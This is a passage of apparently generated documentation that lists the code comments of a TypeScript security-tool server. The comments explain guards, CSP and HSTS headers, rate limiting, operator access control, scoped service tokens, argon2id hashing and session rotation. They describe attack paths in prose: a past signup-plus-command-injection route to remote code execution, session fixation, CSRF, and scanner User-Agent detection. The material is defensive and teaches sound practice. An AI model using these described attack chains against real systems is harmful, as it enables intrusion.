 *    - middleware starts attaching something new to the request
 */
```

**Line 27** 

```
/**
 * The signed-in analyst, as this project defines one.
 *
 * This used to be Supabase's User type. Authentication is now argon2id plus a
 * sessions table this project owns (5.5, 5.6), so the shape is ours too - and
 * it is deliberately small: an email and a role, which is all any route here
 * has ever actually used.
 */
```

**Line 45** 

```
/** Correlation id stamped by attachRequestId (4.1). */
```

**Line 47** 

```
/** The Supabase user, when one was resolved (5.1 / 5.2). */
```

**Line 49** 

```
/**
       * True when this request was admitted as an ANONYMOUS demo visitor.
       * Routes use it to pick the smaller limits and to withhold cost detail.
       */
```

**Line 54** 

```
/** A verified service token (5.4), when the caller is a program. */
```

## src/server/04-http/guards.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  4.2  GUARDS - the two cheapest refusals, run before anything else
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    ipGuard  - is this address already blocked, locally or by CrowdSec?
 *    uaGuard  - does the caller announce itself as a vulnerability scanner?
 *
 *  WHY THESE RUN FIRST
 *    A Map lookup costs microseconds. An AI call costs five seconds and real
 *    money. Order your middleware cheapest-refusal-first and the expensive
 *    work only ever runs for requests that deserve it.
 *
 *  HONEST LIMITS OF uaGuard
 *    A User-Agent is chosen by the client, so anyone can simply not say
 *    "sqlmap". This stops unsophisticated automated scanning and nothing more.
 *    It is worth having because it is nearly free, not because it is strong.
 */
```

## src/server/04-http/headers.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  4.4  SECURITY HEADERS - instructions the browser enforces for you
 * ===========================================================================
 *
 *  THE IDEA
 *    These headers do nothing on the server. They are orders to the BROWSER
 *    about what it may do with your page. That makes them unusually good
 *    value: a handful of strings buy protections you would otherwise have to
 *    build.
 *
 *  THE ONE THAT MATTERS MOST
 *    Content-Security-Policy lists where scripts may come from. With
 *    "script-src 'self'", a <script> tag injected into the page simply does
 *    not run - the browser refuses it. That is XSS defeated at the point of
 *    execution rather than at the point of input.
 *
 *    Note the production/development split: 'unsafe-inline' would negate most
 *    of what CSP buys, but Vite's dev server injects inline hot-reload
 *    scripts. So it is allowed in development only, and the production bundle
 *    (which needs only external module scripts) runs under the strict policy.
 *
 *  EDIT THIS FILE WHEN
 *    - you add a third-party script, font, or API host (it must be named in
 *      the matching CSP directive or the browser will block it)
 */
```

**Line 30** 

```
/**
 * Is this request actually arriving over TLS?
 *
 * Behind a proxy the socket is plain HTTP and only X-Forwarded-Proto says
 * otherwise - which Express exposes as req.secure once "trust proxy" is set
 * correctly (8.1). Both checks are needed: neither is sufficient alone.
 */
```

**Line 44** 

```
// The type system loads Geist from Google Fonts (src/index.css). The
```

**Line 45** 

```
// stylesheet comes from fonts.googleapis.com and the font files it references
```

**Line 46** 

```
// from fonts.gstatic.com, so both are named here - without them the browser
```

**Line 47** 

```
// blocks the stylesheet and the UI silently falls back to a system font. This
```

**Line 48** 

```
// is a stylesheet host, not a script host: it cannot run code.
```

**Line 57** 

```
// Same reasoning as HSTS above: this instructs the browser to rewrite every
```

**Line 58** 

```
// http:// subresource to https://. On a plain-HTTP origin that is a
```

**Line 59** 

```
// guaranteed way to break your own page.
```

**Line 68** 

```
// Do not guess a file's type from its content - obey the declared type.
```

**Line 70** 

```
// Refuse to be embedded in a frame (defeats clickjacking).
```

**Line 72** 

```
// Always use HTTPS for this host, for the next two years.
```

**Line 73** 

```
//
```

**Line 74** 

```
// ONLY over a connection that is already HTTPS. This header used to be sent
```

**Line 75** 

```
// unconditionally, including on http://localhost, and it broke development
```

**Line 76** 

```
// in Safari completely:
```

**Line 77** 

```
//
```

**Line 78** 

```
//   1. Safari recorded the HSTS entry for "localhost".
```

**Line 79** 

```
//   2. Every later visit was force-upgraded to https://localhost:3000.
```

**Line 80** 

```
//   3. The server speaks plain HTTP, so the JS and CSS failed with
```

**Line 81** 

```
//      "An SSL error has occurred", and the page rendered BLANK.
```

**Line 82** 

```
//   4. The entry persists for two years, so it kept happening after a
```

**Line 83** 

```
//      rebuild, a restart, and a cache clear.
```

**Line 84** 

```
//
```

**Line 85** 

```
// The RFC says a user agent must ignore HSTS received over a non-secure
```

**Line 86** 

```
// transport, but browsers with HTTPS-first upgrading do not all behave that
```

**Line 87** 

```
// way - and relying on every browser to protect you from a header you should
```

**Line 88** 

```
// not have sent is not a plan. Send it only where it is meaningful.
```

**Line 94** 

```
// Do not leak the full URL to other sites in the Referer header.
```

**Line 96** 

```
// This page needs none of these devices - refuse them all.
```

**Line 101** 

```
// Isolate this page from other tabs and cross-origin resources.
```

**Line 111** 

```
// Do not advertise the framework - free reconnaissance for an attacker.
```

## src/server/04-http/rate-limit.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  4.3  RATE LIMITER - a fixed window per address
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Allows N requests per address per window. Exceeding it earns a strike
 *    (3.1), so a caller who keeps hammering eventually gets blocked outright.
 *
 *  THE ALGORITHM - fixed window, and its known flaw
 *    Each address gets a counter and a reset time. This is the simplest
 *    correct approach, and it has one honest weakness: a caller can send N
 *    requests at the very end of one window and N more at the start of the
 *    next, achieving 2N in a short burst.
 *
 *    A sliding window or token bucket fixes that. Neither is worth the
 *    complexity here, because the real spend ceiling is the dollar budget
 *    (6.2), not the request count.
 *
 *  THE SCALE NOTE THIS FILE USED TO CARRY, NOW ACTED ON
 *    "Counters live in THIS process's memory, so the effective limit
 *     multiplies by instance count - 10/min across 4 instances is 40/min."
 *
 *    With DATABASE_URL set, counters live in throttle_bucket (migration 050),
 *    so the limit written in the configuration is the limit that is actually
 *    enforced, however many instances are running.
 *
 *  THE BUCKET KEY, AND WHY THE WINDOW IS IN IT
 *    `<address>:<route>:<window start>`. Putting the window start in the KEY
 *    rather than in a column means a new window is a NEW ROW, so there is no
 *    reset step at all - nothing has to notice that a window ended and zero a
 *    counter. Old rows simply stop being addressed, and a sweep removes them
 *    later.
 *
 *    That removes a whole class of bug: a reset that races with an increment,
 *    or fails, or runs on one instance and not another.
 *
 *  THE COST, STATED PLAINLY
 *    This is slower than the Map. Every throttled request now makes a
 *    database round trip. At this service's traffic that is irrelevant; at
 *    serious volume it is the first thing to move to a purpose-built store.
 *    Writing that down now is cheaper than discovering it later.
 *
 *  EDIT THIS FILE WHEN
 *    - you move to a shared store
 *    - (to change the actual limits, edit RATE_LIMITS in 1.2)
 */
```

**Line 56** 

```
/**
 * Options for a limiter. `skipOperators` lets an authenticated operator past
 * the count entirely - used on the audit routes, where the request-count limit
 * is an ANONYMOUS abuse guard and an operator's real ceiling is the dollar
 * budget (6.2). Without it, an operator auditing a folder of their own files
 * hit "Stopped after 10 files" on their own tool.
 */
```

**Line 67** 

```
/** Refuse the request, having already decided it is over the limit. */
```

**Line 89** 

```
// An authenticated operator is not the abuse case this limit defends
```

**Line 90** 

```
// against, and their spend is already bounded by the budget governor. Let
```

**Line 91** 

```
// them past the count so a batch of their own files is not throttled.
```

**Line 97** 

```
// First request, or the previous window has expired - start a new one.
```

**Line 109** 

```
// The window start is floored to a multiple of windowMs, so every
```

**Line 110** 

```
// instance computes the SAME key for the same moment without any of them
```

**Line 111** 

```
// having to agree on when the window began.
```

**Line 117** 

```
// Increment and read the new value in ONE statement. Read-then-write
```

**Line 118** 

```
// would let a burst of simultaneous requests all read the same count
```

**Line 119** 

```
// and all decide they were under the limit - the same race the budget
```

**Line 120** 

```
// governor (6.2) and the strike counter (3.1) close the same way.
```

**Line 136** 

```
// FAIL OPEN, deliberately, and for the same reason as the block lookup
```

**Line 137** 

```
// in 3.1: refusing every request because the database blinked turns a
```

**Line 138** 

```
// storage problem into a total outage, including for whoever is trying
```

**Line 139** 

```
// to fix it. A rate limiter exists to shape load, not to be the thing
```

**Line 140** 

```
// that takes the service down.
```

**Line 141** 

```
//
```

**Line 142** 

```
// The budget governor (6.2) is the opposite case and fails CLOSED,
```

**Line 143** 

```
// because the harm there is real money rather than extra load.
```

**Line 153** 

```
/**
 * Delete expired buckets. Called on a timer by 08-app.
 *
 * A table nothing ever deletes from grows without limit, and these rows are
 * pure garbage within the minute. The index on window_ends_at (migration 050)
 * exists for exactly this statement.
 */
```

## src/server/04-http/request.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  4.1  REQUEST IDENTITY - who is asking, and which request is this
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Stamps every request with a unique id, and provides the two accessors
 *    every other layer uses: getIP() and getRid().
 *
 *  WHY A REQUEST ID
 *    One request touches a dozen modules and can produce log lines from all of
 *    them. Without a shared id you cannot tell which lines belong together.
 *    It also goes back to the caller in X-Request-Id, so a user reporting
 *    "the audit failed" can quote an id that finds the exact trace.
 *
 *  WHY getIP() STRIPS ::ffff:
 *    Node reports IPv4 addresses over an IPv6 socket as "::ffff:1.2.3.4".
 *    Left alone, the same visitor would appear as two different addresses to
 *    the rate limiter and the block list.
 *
 *  SEE ALSO
 *    8.1 sets Express's "trust proxy" from TRUST_PROXY_HOPS, which decides
 *    whether req.ip may be taken from a header. Get that wrong and every
 *    IP-based control in the app can be bypassed.
 */
```

**Line 51** 

```
/** True when the request was admitted as an anonymous demo visitor (5.2). */
```

**Line 56** 

```
/** The Supabase user attached by 5.2, or null for an anonymous visitor. */
```

## src/server/05-auth/access.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  5.2  ACCESS CONTROL - the difference between "who" and "may"
 * ===========================================================================
 *
 *  THE DISTINCTION THIS FILE EXISTS TO ENFORCE
 *
 *    AUTHENTICATION  "Who are you?"          A session cookie answers this (5.6).
 *    AUTHORISATION   "What may you do?"      ALLOWED_OPERATORS answers this.
 *
 *  SUPABASE IS GONE
 *    Authentication used to be a third-party service. It is now argon2id
 *    (5.5) plus a sessions table (5.6) this project designed. The
 *    authorisation boundary below is unchanged, because it was never the part
 *    Supabase was doing.
 *
 *  THE BUG THAT MADE IT MATTER (MUST-FIX severity)
 *    The original code accepted ANY valid Supabase session as full access. But
 *    Supabase signup is open to the internet by default - so anyone could
 *    register and instantly become a full operator.
 *
 *    Combined with the command-injection flaw (3.6), that produced a complete
 *    remote-code-execution path reachable by any stranger who clicked "sign
 *    up". Neither finding was remarkable alone. Noticing that they COMBINE is
 *    the part that mattered.
 *
 *  FAIL CLOSED
 *    An empty ALLOWED_OPERATORS denies EVERYONE. A misconfiguration that locks
 *    you out is recoverable; one that lets the world in is not.
 *
 *  THE TWO GATES
 *    requireOperator   privileged routes. Never widened by public demo mode.
 *    allowAnalysis     audit and URL scan. Operators always pass; anonymous
 *                      callers pass too when PUBLIC_DEMO is on, and are marked
 *                      isPublic so routes apply the smaller limits.
 *
 *  EDIT THIS FILE WHEN
 *    - you add a route that needs a different level of access
 *    - you introduce roles beyond "operator" and "visitor"
 */
```

**Line 58** 

```
/** The authorisation boundary. Empty means nobody is authorised. */
```

**Line 67** 

```
/**
 * Resolve the caller from their session cookie. Never throws.
 *
 * WHAT REPLACED WHAT
 *   This used to ask Supabase. It now reads access_grant (5.6), which means
 *   the identity, the authorisation list and the revocation are all things
 *   this project owns and can explain.
 */
```

**Line 85** 

```
/** Resolve the caller and say whether they are an operator. Never throws. */
```

**Line 91** 

```
// an unreadable session is simply not an operator here
```

**Line 95** 

```
// ---------------------------------------------------------------------------
```

**Line 96** 

```
// 5.2.1  Privileged routes
```

**Line 97** 

```
// ---------------------------------------------------------------------------
```

**Line 120** 

```
// ---------------------------------------------------------------------------
```

**Line 121** 

```
// 5.2.2  Analysis routes
```

**Line 122** 

```
// ---------------------------------------------------------------------------
```

**Line 130** 

```
// Operators: full limits, cost detail visible.
```

**Line 137** 

```
// Not an operator, and the demo is closed.
```

**Line 151** 

```
// Demo visitor. Admit only if the WORST CASE for this request still fits the
```

**Line 152** 

```
// budget, so the cap holds even when a request turns out to be expensive.
```

## src/server/05-auth/bearer.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  5.4  BEARER TOKENS - letting programs in, and keeping them out of /execute
 * ===========================================================================
 *
 *  WHAT THIS ADDS
 *    A second way to authenticate: `Authorization: Bearer snt_...`, checked
 *    against SERVICE_TOKEN (5.3) rather than against a Supabase session.
 *
 *  TWO CREDENTIALS, ONE HEADER
 *    Both a session JWT and a service token arrive as `Bearer <something>`,
 *    which is a real hazard rather than a tidy coincidence. The `snt_` prefix
 *    is what tells them apart, and 5.1 now declines a `snt_` value instead of
 *    sending it to Supabase.
 *
 *    That mattered more than it looks. Without the guard, a valid service
 *    token was handed to Supabase, rejected, and earned the caller an IP
 *    STRIKE - so an MCP client using a perfectly good token would block its
 *    own address on the third request, with nothing in the logs pointing at
 *    the cause.
 *
 *    "This is not a session" and "this session is invalid" are different
 *    answers. Only the second deserves a strike.
 *
 *  THE ASYMMETRY THIS FILE ENCODES
 *    A token may run an audit. A token may NEVER run a command.
 *
 *    Command execution has been operator-only, behind a real human login, for
 *    the life of this project. No token scope permits it (5.3) and the
 *    database refuses to store one that claims to (migration 140) - but
 *    rejectBearer below is a third, cheaper lock right at the door, because
 *    the cost of being wrong here is remote code execution and the cost of an
 *    extra four-line middleware is nothing.
 *
 *  EDIT THIS FILE WHEN
 *    - a route needs a new scope
 *    - the token header format changes
 */
```

**Line 48** 

```
/** The raw service token on this request, if one was presented. */
```

**Line 56** 

```
/**
 * Resolve a service token, if one was presented.
 *
 * WHY AN ABSENT TOKEN IS NOT AN ERROR
 *   This runs on routes that also accept a human session and, in demo mode,
 *   anonymous callers. Its job is to answer "is there a token, and is it
 *   good", not to decide whether the request may proceed. That decision
 *   belongs to the gate below, which knows what the route requires.
 *
 * WHY A BAD TOKEN IS REFUSED HERE RATHER THAN IGNORED
 *   Falling through to anonymous access would mean a revoked token silently
 *   downgrades to demo limits instead of failing. The operator who revoked it
 *   would see the calls continuing and reasonably conclude revocation was
 *   broken.
 */
```

**Line 87** 

```
// Deliberately one message for revoked, expired and never-issued. Telling
```

**Line 88** 

```
// a caller which one would confirm whether they had guessed a real token.
```

**Line 102** 

```
/**
 * The gate for analysis routes: a scoped token, or whatever 5.2 allows.
 *
 * WHY THE TWO PATHS ARE COMPOSED HERE RATHER THAN INSIDE allowAnalysis
 *   allowAnalysis reasons about people: operators, demo visitors, budgets. A
 *   token is not a person and has none of those questions. Teaching one
 *   function both vocabularies would make it harder to read and easier to get
 *   wrong; composing them keeps each one about a single idea.
 */
```

**Line 130** 

```
// A token is never a demo visitor: it belongs to a named operator and
```

**Line 131** 

```
// gets the full limits, not the public ones.
```

**Line 137** 

```
/**
 * Refuse a service token outright. For routes no program may reach.
 *
 * THE THIRD LOCK
 *   No scope permits command execution (5.3), and migration 140 refuses to
 *   store a token that claims one. This is still worth writing, because the
 *   two locks above both live in places a future change could plausibly touch
 *   for an unrelated reason, and the cost of being wrong on this particular
 *   route is remote code execution.
 *
 *   Four lines against that outcome is not paranoia, it is arithmetic.
 */
```

## src/server/05-auth/password.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  5.5  PASSWORDS - hashing, verifying, and why argon2id
 * ===========================================================================
 *
 *  HASHING IS NOT ENCRYPTION
 *    Encryption is a locked box: with the key you get the original back.
 *    Hashing is a blender. Put in a strawberry, get smoothie, and there is no
 *    un-blend.
 *
 *    So how do you check a password you cannot reverse? You blend the guess
 *    and compare smoothies. Same input always produces the same output, so a
 *    match proves the password was right - and the password itself was never
 *    stored.
 *
 *    That is the whole reason a breach is a scandal for some companies and a
 *    shrug for others. You cannot leak what you never had.
 *
 *  WHY argon2id AND NOT bcrypt, SHA-256, OR ANYTHING FAST
 *    An attacker holding stolen hashes guesses offline, as fast as their
 *    hardware allows. A modern graphics card computes billions of simple
 *    hashes per second, because it has thousands of small cores that each do
 *    the same cheap arithmetic.
 *
 *    argon2id is deliberately slow AND deliberately MEMORY-HUNGRY, and the
 *    second part is the clever half. Force every guess to allocate 19 MB and
 *    a GPU's advantage evaporates: its cores have very little memory each, so
 *    it can no longer run thousands of guesses side by side.
 *
 *    For an honest user logging in: about 50 to 100 milliseconds, once.
 *    Unnoticeable. For an attacker: billions of guesses per second becomes
 *    thousands. A password that would have fallen in an hour now takes
 *    centuries.
 *
 *    THAT TRADE - unnoticeable for the user, ruinous for the attacker - is
 *    the entire design, and it is the thing to be able to explain.
 *
 *    The "id" is a hybrid of two variants: argon2i resists side-channel
 *    attacks, argon2d resists GPU cracking, and argon2id takes both. It is
 *    the variant RFC 9106 recommends when you have no specific reason to
 *    choose otherwise.
 *
 *  WHY THERE IS NO SALT PARAMETER HERE
 *    A salt stops one precomputed table from cracking every account at once,
 *    and stops two users with the same password having the same hash. The
 *    argon2 library generates a random one per call and stores it INSIDE the
 *    returned string, along with the parameters used.
 *
 *    That is why the stored value looks like
 *      $argon2id$v=19$m=19456,t=2,p=1$<salt>$<hash>
 *    and why verification needs nothing but that string and the password.
 *    It also means raising the cost later does not invalidate old hashes -
 *    each one remembers how it was made.
 *
 *  CONTRAST WITH THE OTHER TWO SECRETS IN THIS SYSTEM
 *    Session tokens (5.4) and service tokens (5.3) use plain SHA-256, and
 *    that is not an inconsistency.
 *
 *    argon2 exists to defend a GUESSABLE secret. A password might be
 *    "sentinel2026". Those tokens are 32 bytes from a cryptographic random
 *    source - unguessable - so slowness would buy nothing and would tax every
 *    single authenticated request.
 *
 *    MATCH THE DEFENCE TO THE ACTUAL THREAT, not to a habit.
 *
 *  EDIT THIS FILE WHEN
 *    - the cost parameters need raising (see the note on rehashing below)
 *    - password policy changes
 */
```

**Line 73** 

```
/**
 * Cost parameters, following the RFC 9106 second recommended option.
 *
 *   memoryCost  19456 KiB (19 MiB) - the GPU-resistant part
 *   timeCost    2 passes over that memory
 *   parallelism 1 lane
 *
 * WHY THESE ARE CONFIGURABLE BUT NOT LOWERED BY DEFAULT
 *   Hardware gets faster, so today's setting is tomorrow's weak one. Reading
 *   them from the environment means raising the cost is a config change.
 *
 *   The floor is not configurable downward past what is defended here,
 *   because a setting that can be quietly weakened is not a defence. If a
 *   machine genuinely cannot afford 19 MiB per login, the honest fix is a
 *   better machine, not a worse hash.
 */
```

**Line 96** 

```
/** The shortest password this system will accept. */
```

**Line 99** 

```
/**
 * Why 12 and not 8, and why there is no "must contain a symbol" rule.
 *
 * Composition rules ("one uppercase, one digit, one symbol") reliably produce
 * `Password1!` - and they push people toward passwords that are hard to
 * remember and easy to guess, because everyone applies the same
 * transformations to the same weak base.
 *
 * Length is what actually costs an attacker something, so length is what is
 * required. This follows NIST SP 800-63B, which recommends exactly this:
 * require length, drop composition rules, and do not force periodic rotation.
 */
```

**Line 122** 

```
// argon2 hashes bytes, and a pathological input would mean a pathological
```

**Line 123** 

```
// amount of work per login attempt - which is a denial of service someone
```

**Line 124** 

```
// can trigger without an account.
```

**Line 132** 

```
/** Hash a password for storage. The salt and parameters travel with it. */
```

**Line 139** 

```
/**
 * Check a password against a stored hash.
 *
 * WHY A MALFORMED HASH RETURNS false RATHER THAN THROWING
 *   A row whose digest is corrupt, truncated, or left over from an older
 *   scheme should mean "this password does not match", not a 500. Throwing
 *   would turn one bad row into an error the user cannot act on, and would
 *   distinguish it from a wrong password - which tells an attacker something
 *   about the account.
 */
```

**Line 155** 

```
// No options passed, deliberately. verify() reads the parameters from
```

**Line 156** 

```
// inside the stored hash, which is exactly why raising the cost later
```

**Line 157** 

```
// does not lock anybody out - each hash remembers how it was made.
```

**Line 158** 

```
// TypeScript catches the mistake of passing them: VerifyOptions and the
```

**Line 159** 

```
// hashing options have nothing in common.
```

**Line 166** 

```
/**
 * Does this hash use weaker parameters than we now require?
 *
 * WHY THIS EXISTS
 *   Raising the cost does not re-hash anything: existing rows keep the
 *   parameters they were made with, for ever, unless something notices.
 *
 *   The only moment the plaintext password is available to re-hash is DURING
 *   A SUCCESSFUL LOGIN. So the login path checks this, and silently upgrades
 *   the stored hash when it is behind. Users are migrated as they arrive, and
 *   nobody has to be told anything.
 */
```

**Line 182** 

```
// Unparseable means it was not made by this scheme at all, so it
```

**Line 183** 

```
// certainly needs replacing.
```

## src/server/05-auth/session.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  5.6  SESSIONS - proving who you are, once, then carrying a wristband
 * ===========================================================================
 *
 *  THE IDEA
 *    A theme park checks your identity at the gate and gives you a wristband.
 *    Every ride checks the band. You do not re-prove who you are at each one.
 *
 *    The session token is the wristband: 32 random bytes, issued after a
 *    successful login, presented on every subsequent request.
 *
 *  ROTATION, AND THE ATTACK IT CLOSES
 *    An attacker hands you a wristband before you reach the gate. "Here, use
 *    mine." You go to the gate, prove who you are, and the park upgrades THAT
 *    BAND to VIP. The attacker still has the number written down, and now it
 *    opens doors it did not before.
 *
 *    That is SESSION FIXATION, and the fix is one rule:
 *
 *        WHEN PRIVILEGES CHANGE, THROW THE TOKEN AWAY AND ISSUE A NEW ONE.
 *
 *    So logging in never reuses a session. It creates one, and revokes
 *    whatever the caller was holding.
 *
 *  REVOCATION IS SERVER-SIDE, AND THAT IS THE POINT
 *    Signing out sets revoked_at on the row. It does not merely delete the
 *    browser's copy - a stolen token would still work if it did, and "log out
 *    of all devices" would be a lie.
 *
 *  WHY THE STORED VALUE IS A DIGEST
 *    Same reasoning as service tokens (5.3), and it matters as much. If this
 *    table held live tokens and the database leaked, an attacker would not
 *    need to crack a single password - they would paste the tokens into a
 *    browser and be signed in as every user immediately.
 *
 *    SHA-256, not argon2: a 32-byte random token is unguessable, so slowness
 *    would buy nothing and would tax every authenticated request.
 *
 *  EDIT THIS FILE WHEN
 *    - session lifetime changes
 *    - a new event should force rotation
 */
```

**Line 50** 

```
/**
 * Eight hours. Long enough for a working day, short enough that a token
 * lifted from a shared machine is not useful tomorrow.
 *
 * There is no "remember me" and no sliding renewal, deliberately: both extend
 * the window in which a stolen token works, and neither is worth it for a
 * tool whose sessions are measured in hours of active use.
 */
```

**Line 71** 

```
/**
 * Issue a session, revoking any the caller already held.
 *
 * `previousToken` is what closes session fixation: if the caller arrived
 * carrying a session, it dies here rather than being upgraded.
 */
```

**Line 103** 

```
/**
 * Resolve a session token to the analyst holding it, or null.
 *
 * One join, so a request costs one round trip rather than two. Expiry and
 * revocation are evaluated BY THE DATABASE - `expires_at > now()` uses the
 * database's clock, so instances with skewed clocks cannot disagree about
 * whether a session is still alive.
 */
```

**Line 141** 

```
/** Sign out. Takes effect on the very next request, everywhere. */
```

**Line 154** 

```
/** Sign out everywhere. For a password change, or a suspected compromise. */
```

**Line 167** 

```
/**
 * Delete grants that expired long ago.
 *
 * Not immediately on expiry: a recently expired grant still answers "was this
 * session alive when that event was recorded", which a security tool should
 * be able to answer about itself. Thirty days is the compromise between that
 * and a table that grows for ever.
 */
```

**Line 185** 

```
// ---------------------------------------------------------------------------
```

**Line 186** 

```
//  5.6.1  The cookie
```

**Line 187** 

```
// ---------------------------------------------------------------------------
```

**Line 191** 

```
/**
 * Read the session token from a request.
 *
 * Cookie first, Authorization header second. The cookie is how a browser
 * carries it; the header exists for curl and for tests, which have no cookie
 * jar. A service token (snt_) is NOT a session and is skipped here - 5.4
 * handles those, and treating one as a failed session would earn the caller
 * a strike for using a perfectly valid credential.
 */
```

**Line 220** 

```
/**
 * The Set-Cookie value for a session, with every flag that matters.
 *
 *   HttpOnly       JavaScript on the page CANNOT read this cookie. If an
 *                  attacker ever gets a script onto the page, the first thing
 *                  it does is steal the login token. In localStorage that is
 *                  a one-line theft; here the script literally cannot see it,
 *                  while the browser still sends it on every request.
 *
 *                  This is the concrete reason to move off a localStorage JWT.
 *
 *   SameSite=Strict  The browser sends this cookie ONLY on requests that
 *                  started from this site. An attacker's page containing a
 *                  hidden form that posts to /api/execute would otherwise
 *                  have your cookie attached automatically, and the request
 *                  would look entirely legitimate. That is CSRF, and this
 *                  flag closes it.
 *
 *                  Strict rather than Lax on purpose: Lax still sends the
 *                  cookie on top-level navigations, and this application has
 *                  no need to be linked into from elsewhere.
 *
 *   Secure         Only over HTTPS. Without it, anyone on the same coffee
 *                  shop wifi reads the wristband off the wire.
 *
 *                  Set only when the request actually arrived over HTTPS.
 *                  Sending Secure over plain http means the browser DISCARDS
 *                  the cookie and login silently fails on localhost - the
 *                  same class of self-inflicted wound as sending HSTS over
 *                  http, which cost this project an afternoon (4.5).
 *
 *   Path=/         One session for the whole application.
 *   Max-Age        So the browser drops it when the server would anyway.
 */
```

**Line 270** 

```
/** The Set-Cookie value that clears the session. */
```

## src/server/05-auth/token.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  5.3  SERVICE TOKENS - minting and checking credentials for machines
 * ===========================================================================
 *
 *  WHAT A SERVICE TOKEN IS FOR
 *    A program calling this API has no browser, so it cannot hold a cookie
 *    and cannot complete a login. It needs a credential it can put in a
 *    header and keep for months. That is a bearer token.
 *
 *  THE THREE RULES THIS FILE ENFORCES
 *    1. The raw token exists exactly once, in the return value of mint().
 *       It is never stored, never logged, never returned again.
 *    2. Every check goes through the database, so revocation is instant
 *       rather than "instant once the cache expires".
 *    3. A token carries scopes, and a scope it does not carry is refused.
 *
 *  WHY THE SHAPE IS `snt_<random>`
 *    A credential should announce what it is. Secret scanners - GitHub's
 *    included - find pushed credentials by recognising prefixes like this
 *    one. An anonymous blob of base64 in a commit looks like data; `snt_`
 *    looks like a leaked key, and something notices.
 *
 *  EDIT THIS FILE WHEN
 *    - a new scope is needed (add it HERE and in db/migrations, as a new
 *      migration - the database is the authority, this is the convenience)
 *    - token lifetime policy changes
 */
```

**Line 32** 

```
/**
 * Every scope this system recognises.
 *
 * DELIBERATELY ABSENT: anything that reaches /api/execute.
 *
 * Command execution has been operator-only, behind a real human login, for
 * the life of this project. A bearer token held by an automated agent is
 * exactly the credential that would quietly erode that - the failure mode is
 * a program deciding on its own to run a shell command, with a valid
 * credential, and nobody watching.
 *
 * This list is duplicated as a CHECK constraint in db/migrations. That is not
 * an oversight. If this file is ever wrong, the DATABASE still refuses, so
 * widening the boundary takes a reviewed migration rather than one edit here.
 */
```

**Line 47** 

```
// events:ingest is a MACHINE scope, and that is the whole point of it being
```

**Line 48** 

```
// here rather than behind requireOperator like execute and scan. A log
```

**Line 49** 

```
// shipper is an automated agent by definition - a person does not hand-post
```

**Line 50** 

```
// syslog - so a bearer token is the correct credential for it, unlike command
```

**Line 51** 

```
// execution which must never be reachable by a token at all. It grants only
```

**Line 52** 

```
// writing events in; reading and searching them is a separate concern with
```

**Line 53** 

```
// its own scope when that route exists.
```

**Line 67** 

```
/** The raw token. Shown to the operator ONCE. Never obtainable again. */
```

**Line 73** 

```
/**
 * SHA-256, not argon2, and the difference is the point.
 *
 * argon2 exists to defend a GUESSABLE secret. A password might be a
 * dictionary word, so slowness is what makes a billion guesses impractical.
 *
 * A token is 32 bytes from a cryptographic random source. There are more
 * possible values than atoms in the observable universe; nobody is guessing
 * one. Making the check slow would buy nothing and would add that cost to
 * every single authenticated API call.
 *
 * Match the defence to the actual threat.
 */
```

**Line 90** 

```
/**
 * Issue a new token.
 *
 * Returns the raw value, which the caller must show once and then forget.
 * Nothing in this system can recover it afterwards - only the digest is kept.
 */
```

**Line 114** 

```
// base64url: safe in a header, in a URL, and in a shell without quoting.
```

**Line 129** 

```
/**
 * Check a token and return who it belongs to, or null.
 *
 * WHY EVERY CALL HITS THE DATABASE
 *   Caching this would make revocation take effect "soon" instead of NOW.
 *   For a credential whose main revocation reason is "it leaked", soon is the
 *   wrong answer. The lookup is a unique index probe on 32 bytes - cheap
 *   enough that trading correctness for it would be a bad deal.
 *
 * WHY THE RETURN IS null AND NOT AN ERROR
 *   Expired, revoked, and never-existed are all the same answer to whoever
 *   is asking: no. Distinguishing them in the response would tell an attacker
 *   whether they had guessed a real token, which is information they should
 *   not be given.
 */
```

**Line 164** 

```
// The unique index already matched, so this is belt and braces rather than
```

**Line 165** 

```
// the real check. It costs nothing and removes any argument about whether
```

**Line 166** 

```
// the comparison above could ever leak timing.
```

**Line 169** 

```
// Fire-and-forget. A failed write here must not fail the request: knowing
```

**Line 170** 

```
// when a token was last used is useful, and it is not worth refusing a
```

**Line 171** 

```
// valid caller over.
```

**Line 176** 

```
/* observability, not correctness */
```

**Line 186** 

```
/**
 * Does this identity carry the scope required?
 *
 * NOTE THE EXPLICIT EMPTY CHECK. `[].every(...)` is TRUE in JavaScript, so a
 * scopeless token would pass a naively written "has every required scope"
 * test while a properly scoped one could fail. The database refuses to store
 * an empty scope array for the same reason; this is the second lock.
 */
```

**Line 198** 

```
/** Turn a token off. Takes effect on the very next request. */
```

**Line 211** 

```
/** The tokens an analyst holds. Never includes anything secret. */
```

## src/server/06-ai/audit.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  6.5  THE AUDIT CALL - the only place this app talks to an AI model
 * ===========================================================================
 *
 *  WHAT IT DOES
 *    Sends a payload to a model and returns a structured report, plus the
 *    token counts the provider reported.
 *
 *  HOW THE ANSWER IS FORCED INTO A FIXED SHAPE
 *    The model is handed a "tool" - a named function whose parameters are the
 *    report schema (src/constants.ts) - and tool_choice REQUIRES it to reply
 *    by calling that function. The answer arrives as arguments rather than
 *    prose, so a program can read it.
 *
 *  THE TWO-ATTEMPT DESIGN - and why
 *    Forced function calling is the cleanest way to get structured output and
 *    also the part most likely to be refused by an OpenAI-compatible gateway.
 *    Making the audit depend on it absolutely means one provider quirk takes
 *    down the whole product. So:
 *
 *      Attempt 1   forced function call            (path: "tool")
 *      Attempt 2   plain JSON mode, schema in the  (path: "json")
 *                  prompt - ONLY if attempt 1 was
 *                  refused for a SHAPE reason
 *
 *    Auth, model-name, quota, moderation and network failures are never
